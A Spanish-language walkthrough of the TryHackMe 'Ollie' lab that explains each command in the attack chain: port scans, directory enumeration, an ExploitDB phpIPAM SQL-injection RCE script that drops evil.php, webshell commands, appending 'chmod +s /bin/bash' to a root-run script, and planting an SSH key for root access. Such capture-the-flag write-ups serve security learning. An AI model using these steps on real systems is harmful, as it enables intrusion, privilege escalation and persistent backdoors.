# Comandos explicados — LAB-025 Ollie

La IP de TryHackMe puede cambiar al reiniciar la instancia. Sustituye 10.66.155.193 por la IP vigente. Las contraseñas, cookies, claves y banderas se han omitido o sustituido por marcadores.

## Nmap: servicios comunes

~~~bash
nmap -sC -sV -Pn --top-ports 100 10.66.155.193
~~~

- -sC: ejecuta los scripts predeterminados de Nmap.
- -sV: intenta identificar las versiones de los servicios.
- -Pn: omite la comprobación inicial por ping y trata el host como activo.
- --top-ports 100: limita el escaneo a los cien puertos más comunes.

La salida encontró SSH en 22/tcp y HTTP en 80/tcp.

## Nmap: todos los puertos

~~~bash
nmap -Pn -p- --open -T5 10.66.155.193
~~~

-p- examina los puertos TCP del 1 al 65535; --open muestra solo puertos abiertos; -T5 usa una temporización muy rápida, que puede perder fiabilidad en redes lentas. Esta búsqueda encontró 1337/tcp.

El escaneo SYN necesita privilegios:

~~~bash
sudo nmap -sS -sV -Pn -p- --open -T5 10.66.155.193
~~~

El error inicial de Nmap sin sudo indicaba que -sS requiere root en la máquina atacante. El escaneo posterior confirmó SSH, Apache y el servicio interactivo 1337.

## Revisar robots.txt y el host virtual

~~~bash
curl -sS http://10.66.155.193/robots.txt
curl -sS -i --resolve ollieshouse.thm:80:10.66.155.193 http://ollieshouse.thm/
~~~

curl realiza peticiones HTTP. -sS oculta el medidor de progreso pero mantiene los errores; -i muestra los encabezados HTTP. --resolve asigna el dominio a la IP indicada para esa petición y conserva el encabezado Host esperado por la aplicación.

## Enumerar directorios

~~~bash
gobuster dir -u http://10.66.155.193/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak -t 20
~~~

Gobuster prueba nombres de rutas con la lista common.txt. -x agrega extensiones; -t 20 usa veinte solicitudes concurrentes. Los directorios app, api, install y otros componentes de phpIPAM confirmaron la tecnología, pero no eran por sí solos acceso.

## Interactuar con el puerto 1337

~~~bash
nc -nv 10.66.155.193 1337
~~~

nc abre una conexión TCP. -n evita DNS y -v muestra el estado. El servicio pregunta el nombre y el motivo de la visita; Bulldog es la respuesta aceptada. El servicio devuelve credenciales del panel. Los valores se mantienen privados.

## Buscar y ejecutar el exploit de phpIPAM

~~~bash
searchsploit phpIPAM
sed -n '1,240p' /usr/share/exploitdb/exploits/php/webapps/50963.py
~~~

SearchSploit consulta la copia local de ExploitDB. El archivo 50963.py documenta RCE autenticada para phpIPAM 1.4.5 mediante SQL Injection y escritura con INTO OUTFILE.

~~~bash
python3 /usr/share/exploitdb/exploits/php/webapps/50963.py -url http://10.66.155.193 -usr admin -pwd '[credencial privada del servicio 1337]' -cmd id --path /var/www/html
~~~

- -url: base del sitio vulnerable.
- -usr y -pwd: cuenta administrativa.
- -cmd: comando de prueba ejecutado por el archivo PHP escrito por el exploit.
- --path: directorio web escribible donde se guardó evil.php.

La salida uid=33(www-data) confirmó ejecución como la cuenta del servidor web. No publiques contraseñas reales en capturas o repositorios.

## Usar el webshell

~~~bash
curl -sS --get --data-urlencode 'cmd=ls -la /home/ollie' http://10.66.155.193/evil.php
~~~

--get coloca los datos en la URL de una petición GET. --data-urlencode codifica espacios y caracteres especiales para que el parámetro cmd llegue correctamente. El webshell ejecuta el valor de cmd en el servidor.

## Cambiar de usuario

La contraseña en config.php pertenecía a la base de datos y no servía para ollie. Se usó la contraseña divulgada por el servicio 1337 con su. SSH no aceptaba autenticación por contraseña, así que el cambio local necesitó una pseudo-terminal:

~~~bash
{ sleep 1; printf '[contraseña privada]
'; } | script -qec 'su - ollie -c "id; cat /home/ollie/user.txt"' /dev/null
~~~

- sleep espera a que su muestre el prompt antes de enviar la contraseña.
- script crea una pseudo-terminal para que su pueda solicitarla.
- La contraseña se sustituye aquí por un marcador y no se incluye en el repositorio.

## Comprobar la escalada

~~~bash
getcap -r / 2>/dev/null
ls -l /usr/bin/feedme
cat /usr/bin/feedme
~~~

getcap enumera capacidades de Linux; 2>/dev/null oculta los errores por directorios no accesibles. feedme era de root y escribible por el grupo ollie.

Como ollie se añadió esta orden al script, no se cambió desde www-data:

~~~bash
echo chmod +s /bin/bash >> /usr/bin/feedme
~~~

Tras la ejecución del trabajo root, Bash obtuvo SUID. /bin/bash -p conserva el identificador efectivo elevado:

~~~bash
/bin/bash -p -c 'id; cat /root/root.txt'
~~~

El resultado euid=0(root) confirma privilegios root. Los valores de user.txt y root.txt no se publican.

## Obtener una consola interactiva root

Para el acceso SSH, se generó una clave temporal en Parrot y su clave pública se añadió a /home/ollie/.ssh/authorized_keys. La clave privada permaneció en Parrot:

~~~bash
ssh-keygen -q -t ed25519 -N '' -f /tmp/ollie-thm-20261202 -C ollie-thm
ssh -tt -i /tmp/ollie-thm-20261202 -o IdentitiesOnly=yes ollie@10.66.155.193 '/bin/bash -p -i'
~~~

- -t ed25519: algoritmo de la clave.
- -f: ubicación del par de claves.
- -N '': clave sin frase de paso, adecuada solo para esta práctica temporal.
- -tt: solicita una TTY interactiva.
- -i: indica la clave privada.
- IdentitiesOnly=yes: SSH usa la clave indicada.
- /bin/bash -p -i: abre Bash interactivo conservando euid 0.

La verificación final fue id con euid=0(root) y whoami con root.
